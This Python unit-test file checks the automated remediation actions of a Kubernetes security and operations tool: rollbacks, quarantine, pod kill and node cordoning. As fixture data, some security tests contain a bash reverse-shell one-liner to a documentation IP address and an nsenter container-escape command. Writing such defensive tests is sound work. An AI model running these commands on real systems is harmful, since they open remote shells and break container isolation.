"""Unit tests for OpsExecutor and SecurityExecutor closed-loop behaviors."""

from __future__ import annotations

import unittest

from laya_engine.backends import HeuristicBackend
from sentinel.config import SentinelConfig
from sentinel.correlator import Correlator, Signal
from sentinel.executors import OpsExecutor, RollbackSnapshot, SecurityExecutor
from sentinel.kube_client import DeploymentInfo, FakeKubeClient, NodeInfo, PodInfo
from sentinel.laya_client import LayaClient
from sentinel.notifier import Notifier
from sentinel.policy_gate import PolicyGate


class TestExecutors(unittest.TestCase):
    def _setup(self, **cfg_overrides):
        cfg = SentinelConfig(in_cluster=False, laya_mode="inprocess", **cfg_overrides)
        kube = FakeKubeClient()
        laya = LayaClient(mode="inprocess", backend=HeuristicBackend())
        corr = Correlator()
        gate = PolicyGate(cfg)
        notifier = Notifier()
        ops = OpsExecutor(cfg, kube, laya, corr, gate, notifier)
        sec = SecurityExecutor(cfg, kube, laya, corr, gate, notifier)
        return cfg, kube, ops, sec, notifier

    def test_ops_bad_rollout_triggers_rollback(self) -> None:
        _, kube, ops, _, _ = self._setup()
        kube.add_deployment(
            DeploymentInfo(name="checkout", namespace="payments", replicas=3, revision=4, previous_revision=3)
        )
        kube.add_pod(PodInfo(name="checkout-abc", namespace="payments", owner_name="checkout"))
        sig = Signal(
            track="ops",
            namespace="payments",
            workload="checkout",
            pod="checkout-abc",
            reason="CrashLoopBackOff",
            restart_count=4,
            recent_rollout_age_sec=90,
        )
        res = ops.handle(sig, now=100.0)
        self.assertEqual(res.executed_action, "rollback_revision")
        self.assertIn("payments/checkout", kube.rollbacks)
        self.assertEqual(kube.deployments["payments/checkout"].revision, 3)

    def test_ops_verify_and_revert_scale_on_regression(self) -> None:
        _, kube, ops, _, _ = self._setup()
        kube.add_deployment(DeploymentInfo(name="api", namespace="web", replicas=2))
        kube.patch_deployment_replicas("web", "api", 3)
        snap = RollbackSnapshot(namespace="web", workload="api", previous_replicas=2)
        reverted = ops.verify_and_revert_if_regressed("scale_replicas", snap, healthy_after=False)
        self.assertTrue(reverted)
        self.assertEqual(kube.deployments["web/api"].replicas, 2)

    def test_security_reverse_shell_network_quarantine_and_reexploit_escalation(self) -> None:
        _, kube, _, sec, _ = self._setup(cooldown_seconds=0, reexploit_threshold=3)
        kube.add_deployment(DeploymentInfo(name="api", namespace="web", replicas=2))
        kube.add_pod(
            PodInfo(name="api-1", namespace="web", owner_name="api"),
            logs=["starting api", "bash -i >& /dev/tcp/198.51.100.2/4444"],
        )

        sig = Signal(
            track="security",
            namespace="web",
            workload="api",
            pod="api-1",
            rule="Terminal shell in container",
            priority="Critical",
            raw_args="bash -i >& /dev/tcp/198.51.100.2/4444",
            image_digest="ghcr.io/org/api@sha256:123",
        )
        res1 = sec.handle(sig, now=10.0)
        self.assertEqual(res1.executed_action, "network_quarantine")
        self.assertEqual(kube.pods["web/api-1"].labels.get("sentinel.laya.io/quarantined"), "true")
        self.assertIn("web/sentinel-quarantine-api-1", kube.network_policies)

        # 2nd hit -> still network_quarantine; 3rd hit -> escalates to Sec-3 quarantine_workload (replicas=0)
        sec.handle(sig, now=20.0)
        res3 = sec.handle(sig, now=30.0)
        self.assertEqual(res3.executed_action, "quarantine_workload")
        self.assertEqual(kube.deployments["web/api"].replicas, 0)

    def test_security_fallback_snapshot_and_kill_without_network_policy_cni(self) -> None:
        _, kube, _, sec, _ = self._setup(network_policy_cni=False)
        kube.add_pod(
            PodInfo(name="api-1", namespace="web", owner_name="api"),
            logs=["suspicious shell spawned"],
        )
        sig = Signal(
            track="security",
            namespace="web",
            workload="api",
            pod="api-1",
            rule="Terminal shell in container",
            raw_args="bash -i >& /dev/tcp/198.51.100.2/4444",
        )
        res = sec.handle(sig, now=50.0)
        self.assertEqual(res.executed_action, "snapshot_and_kill")
        self.assertIn("web/api-1", kube.deleted_pods)
        self.assertEqual(kube.incident_records[-1]["spec"]["forensicLogs"], ["suspicious shell spawned"])

    def test_security_container_escape_cordons_node(self) -> None:
        _, kube, _, sec, _ = self._setup()
        kube.add_node(NodeInfo(name="worker-4"))
        kube.add_pod(PodInfo(name="evil-pod", namespace="apps", node_name="worker-4", owner_name="evil"))
        sig = Signal(
            track="security",
            namespace="apps",
            workload="evil",
            pod="evil-pod",
            node="worker-4",
            rule="Container escape via nsenter",
            raw_args="nsenter --target 1 --mount --uts --ipc --net --pid",
        )
        res = sec.handle(sig, now=70.0)
        self.assertEqual(res.executed_action, "cordon_node")
        self.assertTrue(kube.nodes["worker-4"].unschedulable)


if __name__ == "__main__":
    unittest.main()
